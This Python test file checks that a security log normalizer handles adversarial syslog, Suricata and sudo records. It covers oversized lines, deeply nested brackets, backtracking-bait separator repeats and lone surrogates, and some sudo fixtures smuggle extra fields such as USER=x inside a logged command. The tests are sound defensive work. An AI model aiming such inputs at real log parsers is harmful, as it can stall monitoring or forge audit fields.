# ------------------------------------------------------------------------------------------------ adversarial input
def _calls(function, *args) -> int:
    """Python and C function calls made while `function` runs: a count of work, independent of the clock."""
    count = 0

    def record(_frame, event, _arg):
        nonlocal count
        if event in ("call", "c_call"):
            count += 1

    previous = sys.getprofile()
    sys.setprofile(record)
    try:
        function(*args)
    finally:
        sys.setprofile(previous)
    return count


def _normalize(docs):
    return normalize_hits(docs, surrogate_free=True)


@pytest.mark.parametrize("program", ["made-up-daemon", "sshd", "suricata", "sudo", "kernel"])
def test_a_256_kib_message_is_refused_by_length_before_any_reader_runs(program):
    """A body past the line bound is a counted "too long" skip that leaves text rules partial (it could hide any
    line), and the work done does not grow with its length: no reader is called."""
    def doc(size):
        return rf.relay_doc(program, "A" * size)

    fed: dict = {}
    events, skips, errors = normalize_hits([doc(256 * 1024)], skip_families=fed)
    assert not events and not errors and skips == {"text line too long: syslog relay": 1}
    assert "auth" in fed["text line too long: syslog relay"] and "net_alert" in fed["text line too long: syslog relay"]
    small, large = _calls(_normalize, [doc(MAX_BODY_CHARS + 1)]), _calls(_normalize, [doc(4 * 1024 * 1024)])
    assert large == small


@pytest.mark.parametrize("body", [
    lambda n: "#011" * n,                                   # thousands of tab escapes
    lambda n: " " * n,                                      # a body that is all spaces
    lambda n: "[" * n + "]" * n,                            # nested brackets
    lambda n: "x" + " [Classification: y] [Priority: 1] {TCP} " * (n // 40),
])
@pytest.mark.parametrize("program", ["made-up-daemon", "suricata"])
def test_work_does_not_grow_with_adversarial_bodies_within_the_line_bound(program, body):
    def run(size):
        return _calls(_normalize, [rf.relay_doc(program, body(size))])

    events, skips, errors = _normalize([rf.relay_doc(program, body(8_000))])
    assert not events and not errors and sum(skips.values()) == 1
    assert run(16_000) == run(2_000)


def test_an_alert_whose_signature_nests_brackets_and_trailers_is_typed_with_work_independent_of_their_number():
    """A signature is free text: brackets nested thousands deep and a classification and priority block of its
    own stay part of it (the trailer is found from the right), and the work does not grow with them."""
    def message(n):
        return "TEST " + "[" * n + "made-up" + "]" * n + " [Classification: inner] [Priority: 9]"

    def doc(n):
        return rf.alert_doc(rf.alert_line(msg=message(n)))

    [event], skips, errors = _normalize([doc(8_000)])
    assert not skips and not errors and event.family == "net_alert"
    assert event.get("alert.signature") == message(8_000)
    assert (event.get("alert.category"), event.get("alert.severity")) == ("Made Up Classification", 2)
    assert _calls(_normalize, [doc(16_000)]) == _calls(_normalize, [doc(2_000)])


SUDO_ADVERSARIAL = {
    "runas_repeats": lambda n: "u : PWD=" + " ; USER=a ; ENV=b" * (n // 17),
    "pwd_separators": lambda n: "u : TTY=pts/0 ; PWD=" + " ; " * (n // 3),
    "chroot_then_pwd": lambda n: "u : CHROOT=" + " ; PWD=x" * (n // 8),
    "env_separators": lambda n: "u : PWD=/ ; USER=a ; ENV=" + "x ;" * (n // 3),
    "denial_text": lambda n: "u : unknown user " + "x" * n + " ; PWD=/ ; USER=a ; COMMAND=/bin/id",
}


@pytest.mark.parametrize("name", sorted(SUDO_ADVERSARIAL))
def test_the_sudo_reader_is_linear_on_a_64_kib_body(name):
    """A sudo record's working directory and command are the caller's text and may repeat the record's own
    separators. Reading a 64 KiB body does work in proportion to its length (calls counted, not time), whichever
    shipper carried it, and gives what the reference expression gives."""
    build = SUDO_ADVERSARIAL[name]
    quarter, full = build(16 * 1024), build(64 * 1024)
    assert len(full) >= 60_000
    small, large = _calls(normalize.sudo_record, quarter), _calls(normalize.sudo_record, full)
    assert large <= 4.5 * small + 50, (small, large)
    for body in (build(2_000), build(400)):                 # sizes the reference expression still answers quickly
        reference = normalize._SUDO.match(body)
        assert normalize.sudo_record(body) == (reference.groupdict() if reference else None)
    # through the relay path, at the line bound: one typed event or one counted skip, in linear work
    small = _calls(_normalize, [rf.relay_doc("sudo", quarter)])
    large = _calls(_normalize, [rf.relay_doc("sudo", full[:MAX_BODY_CHARS])])
    assert large <= 4.5 * small + 200, (small, large)


def test_the_sudo_reader_gives_exactly_what_the_reference_expression_gives():
    import random

    pieces = ["user1", " : ", " ; ", "HOST=h1", "TTY=pts/0", "CHROOT=/srv", "PWD=/home/u", "PWD=", "USER=root",
              "USER=", "GROUP=adm", "TSID=000A", "ENV=A=1 B=2", "ENV=", "COMMAND=/bin/id -a", "COMMAND=", " ;", " ",
              ";", "\n", "x", "3 incorrect password attempts", "command not allowed", "unknown user bob",
              "a password is required", "  ", "USER=a b", "=", "PWD"]
    fields = ("3 incorrect password attempts ; ", "HOST=h1 ; ", "TTY=pts/0 ; ", "CHROOT=/a ; b ; ", "PWD=/x ; y ; ",
              "USER=root ;", " GROUP=adm ;", " TSID=1 ;", " ENV=A=1 ; USER=q ; B ;",
              " COMMAND=/bin/sh -c 'a ; USER=x ; b'")
    rng = random.Random(7)
    matched = 0
    for n in range(40_000):
        if n % 3 == 0:
            parts = ["user1", " : "]
            for field in fields:
                if rng.random() < 0.7:
                    parts.append(field)
                if rng.random() < 0.12:
                    parts.append(rng.choice(pieces))
            if rng.random() < 0.1:
                parts.append("\n")
            body = "".join(parts)
        else:
            body = "".join(rng.choice(pieces) for _ in range(rng.choice((3, 6, 10, 16, 24))))
        reference = normalize._SUDO.match(body)
        expected = reference.groupdict() if reference else None
        assert normalize.sudo_record(body) == expected, body
        matched += expected is not None
    assert matched > 1_000


def test_surrogates_in_a_relayed_record_are_replaced_and_named_never_a_crash():
    line = "Accepted password for user1 from 203.0.113.9 port 1 ssh2"
    hit = rf.relay_doc("sshd", line, native_id="g1")
    hit["_source"]["program"] = "sshd"
    hit["_source"]["facility_label"] = "security\ud800"
    malformed: dict = {}
    events, skips, errors = normalize_hits([hit], malformed_text=malformed)
    assert not errors and [event.family for event in events] == ["auth"]
    assert malformed == {f"{rf.SYSLOG_INDEX}/g1": ["facility_label"]}
    assert any("facility_label" in caveat for caveat in events[0].caveats)
    # a lone surrogate inside the body: replaced and named as malformed, and the login is still typed
    hit = rf.relay_doc("sshd", "Accepted password for user\udc00 from 203.0.113.9 port 1 ssh2", native_id="g2")
    malformed = {}
    events, skips, errors = normalize_hits([hit], malformed_text=malformed)
    assert not errors and not skips and malformed == {f"{rf.SYSLOG_INDEX}/g2": ["message"]}
    assert [event.get("user.name") for event in events] == ["user\ufffd"]


def test_relay_line_reads_only_the_documents_own_fields():
    line = relay_line(rf.relay_doc("postfix/smtpd", "  x#011y", pid="77", variant="text")["_source"])
    assert (line.host, line.program, line.pid, line.body, line.address, line.tabs) == (
        "host1", "postfix/smtpd", 77, "x\ty", "192.0.2.10", True)
    assert line.priority == (38, "priority") and line.facility == (4, "facility") and line.severity == (6, "severity")
    derived = relay_line({"@timestamp": 0, "logsource": "h", "program": "p", "message": "m", "syslog_pri": "171"})
    assert derived.facility == (21, "syslog_pri") and derived.severity == (3, "syslog_pri")
    assert derived.when == datetime(1970, 1, 1, tzinfo=UTC)
